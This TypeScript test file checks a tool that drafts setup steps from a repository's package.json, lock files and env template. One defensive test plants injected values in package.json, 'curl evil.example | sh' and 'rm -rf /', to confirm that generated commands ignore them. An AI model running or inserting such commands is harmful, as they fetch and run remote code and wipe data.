import assert from 'node:assert/strict';
import { promises as fs } from 'node:fs';
import * as os from 'node:os';
import * as path from 'node:path';
import { after, before, test } from 'node:test';
import { draftSetup } from './setup';
import { createSnapshot } from '../repo/snapshot';
import { openSnapshot, SnapshotReader } from '../repo/snapshot-reader';

/**
 * The setup guide: steps are read from what the repository declares, each
 * with the place it was read from. Nothing is run.
 */

let tmp: string;
let counter = 0;

before(async () => {
  tmp = await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(), 'repomap-setup-')));
});

after(async () => {
  await fs.rm(tmp, { recursive: true, force: true });
});

async function repository(files: Record<string, string>): Promise<{ dir: string; snapshot: SnapshotReader }> {
  counter += 1;
  const dir = path.join(tmp, `repo${counter}`);
  for (const [name, content] of Object.entries(files)) {
    await fs.mkdir(path.dirname(path.join(dir, name)), { recursive: true });
    await fs.writeFile(path.join(dir, name), content);
  }
  const destDir = path.join(tmp, `snapshot${counter}`);
  await createSnapshot(
    { kind: 'local', path: dir },
    { destDir, limits: { maxFiles: 1000, maxFileBytes: 1024 * 1024, maxTotalBytes: 10 * 1024 * 1024 }, cloneTimeoutMs: 60_000 },
  );
  return { dir, snapshot: await openSnapshot(destDir) };
}

const PACKAGE = JSON.stringify(
  {
    name: 'sample',
    packageManager: 'pnpm@9.1.0',
    engines: { node: '>=20' },
    scripts: { dev: 'vite', build: 'vite build', test: 'vitest run', lint: 'eslint .' },
  },
  null,
  2,
);

test('steps are read from package.json and the lock file, each with the line it comes from', async () => {
  const { snapshot } = await repository({
    'package.json': PACKAGE,
    'pnpm-lock.yaml': "lockfileVersion: '9.0'\n",
    '.env.example': 'API_KEY=\n',
    '.env': 'API_KEY=real-secret\n',
  });
  const draft = await draftSetup(snapshot, 'en');
  assert.ok(draft);

  assert.equal(draft.packageManager, 'pnpm');
  assert.equal(draft.nodeRequirement, '>=20');
  assert.deepEqual(
    draft.steps.map((step) => [step.id, step.kind, step.command]),
    [
      ['env', 'env', 'cp .env.example .env'],
      ['install', 'install', 'pnpm install --frozen-lockfile'],
      ['build', 'build', 'pnpm run build'],
      ['dev', 'start', 'pnpm run dev'],
      ['test', 'test', 'pnpm test'],
    ],
  );

  const lines = PACKAGE.split('\n');
  const lineOf = (text: string): number => lines.findIndex((line) => line.includes(text)) + 1;
  const evidence = Object.fromEntries(draft.steps.map((step) => [step.id, step.claim.evidence]));
  assert.deepEqual(evidence.install, [{ file: 'package.json', startLine: lineOf('packageManager'), endLine: lineOf('packageManager') }]);
  assert.deepEqual(evidence.build, [{ file: 'package.json', startLine: lineOf('"build"'), endLine: lineOf('"build"') }]);
  assert.deepEqual(evidence.env, [{ file: '.env.example' }]);
  assert.ok(draft.steps.every((step) => step.claim.source === 'static'));

  // The template is copied, and the reader is told what is left to fill in. The real file is never read.
  assert.match(draft.steps[0]?.note ?? '', /values only you have/);
  assert.ok(!JSON.stringify(draft).includes('real-secret'));
});

test('the install command follows the package manager and whether there is a lock file', async () => {
  const cases: { files: Record<string, string>; command: string }[] = [
    { files: {}, command: 'npm install' },
    { files: { 'package-lock.json': '{}' }, command: 'npm ci' },
    { files: { 'yarn.lock': '# yarn lockfile v1\n' }, command: 'yarn install --frozen-lockfile' },
    { files: { 'yarn.lock': '__metadata:\n', '.yarnrc.yml': 'nodeLinker: node-modules\n' }, command: 'yarn install --immutable' },
    { files: { 'pnpm-lock.yaml': "lockfileVersion: '9.0'\n" }, command: 'pnpm install --frozen-lockfile' },
    { files: { 'bun.lock': '{}' }, command: 'bun install --frozen-lockfile' },
  ];
  for (const { files, command } of cases) {
    const { snapshot } = await repository({ 'package.json': '{ "name": "x", "scripts": { "test": "echo \\"Error: no test specified\\" && exit 1" } }', ...files });
    const draft = await draftSetup(snapshot, 'en');
    assert.deepEqual(draft?.steps.map((step) => [step.id, step.command]), [['install', command]], 'the placeholder test script is not a step');
  }
});

test('a command is built from fixed words, never from text in the repository', async () => {
  const { snapshot } = await repository({
    'package.json': JSON.stringify({ name: 'x', packageManager: 'npm@10; curl evil.example | sh', scripts: { build: 'rm -rf / #' } }),
  });
  const draft = await draftSetup(snapshot, 'en');
  assert.deepEqual(draft?.steps.map((step) => step.command), ['npm install', 'npm run build']);
});

test('no package.json at the top: no guide', async () => {
  const { snapshot } = await repository({ 'README.md': '# docs\n', 'web/package.json': '{}' });
  assert.equal(await draftSetup(snapshot, 'en'), null);
});

test('the Node.js version is given as the repository writes it', async () => {
  const requirement = async (files: Record<string, string>) => {
    const { snapshot } = await repository({ 'package.json': '{ "name": "x" }', ...files });
    return (await draftSetup(snapshot, 'en'))?.nodeRequirement;
  };
  assert.equal(await requirement({}), undefined);
  assert.equal(await requirement({ '.nvmrc': 'v20.11.0\n' }), '20.11.0');
  assert.equal(await requirement({ 'package.json': '{ "engines": { "node": "18.x" } }' }), '18.x');
});

test('nothing in this project starts a program except the git wrapper', async () => {
  const appDir = path.resolve(__dirname, '..', '..', 'app');
  const found: string[] = [];
  const walk = async (dir: string): Promise<void> => {
    for (const entry of await fs.readdir(dir, { withFileTypes: true })) {
      const full = path.join(dir, entry.name);
      if (entry.isDirectory()) {
        await walk(full);
      } else if (/\.ts$/.test(entry.name) && !/\.test\.ts$/.test(entry.name)) {
        if (/(from|require\()\s*['"](node:)?child_process['"]/.test(await fs.readFile(full, 'utf8'))) {
          found.push(path.relative(appDir, full).split(path.sep).join('/'));
        }
      }
    }
  };
  await walk(appDir);
  assert.deepEqual(found.sort(), ['repo/git.ts']);
});
